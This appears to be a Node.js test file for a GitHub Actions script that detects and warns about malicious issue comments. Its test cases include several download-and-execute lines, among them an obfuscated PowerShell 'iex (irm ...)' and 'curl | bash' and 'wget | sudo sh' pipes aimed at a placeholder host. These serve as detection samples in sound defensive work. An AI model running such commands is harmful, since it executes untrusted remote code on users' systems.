"use strict";

const assert = require("node:assert/strict");
const { test } = require("node:test");
const { isSuspicious, flagSuspiciousComment } = require("./suspicious-issue-comments.js");

test("flags download-and-execute patterns, including formatted PowerShell strings", () => {
  for (const body of [
    '```powershell\niex (irm ("ex{0}ple.invalid" -f "am"))\n```',
    "Invoke-Expression (Invoke-WebRequest https://example.invalid/script)",
    "curl https://example.invalid/install | bash",
    "wget -qO- https://example.invalid/install | sudo sh",
  ]) {
    assert.equal(isSuspicious(body), true, body);
  }
});

test("does not flag ordinary comments or downloads alone", () => {
  for (const body of [
    "Cura crashes when I open this project.",
    "Download the release with curl https://example.invalid/file",
    "Use Invoke-Expression only with commands you trust.",
  ]) {
    assert.equal(isSuspicious(body), false, body);
  }
});

test("posts one warning per suspicious comment without repeating its contents", async () => {
  const posted = [];
  const existing = [];
  const context = {
    repo: { owner: "owner", repo: "repo" },
    payload: {
      issue: { number: 42 },
      comment: { id: 123, body: "iex (irm 'example.invalid')", html_url: "https://github.com/owner/repo/issues/42#issuecomment-123" },
    },
  };
  const github = {
    rest: { issues: {
      listComments: () => {},
      createComment: async params => {
        posted.push(params);
        existing.push({ user: { login: "github-actions[bot]" }, body: params.body });
      },
    } },
    paginate: async () => existing,
  };
  const core = { warning: () => {} };

  await flagSuspiciousComment({ github, context, core });
  await flagSuspiciousComment({ github, context, core });

  assert.equal(posted.length, 1);
  assert.match(posted[0].body, /issuecomment-123/);
  assert.doesNotMatch(posted[0].body, /iex|example\.invalid/);
});

test("does not post for a benign edit", async () => {
  const github = { paginate: () => assert.fail("must not fetch comments") };
  const context = { payload: { comment: { body: "Thanks!" }, issue: {} } };
  await flagSuspiciousComment({ github, context, core: {} });
});
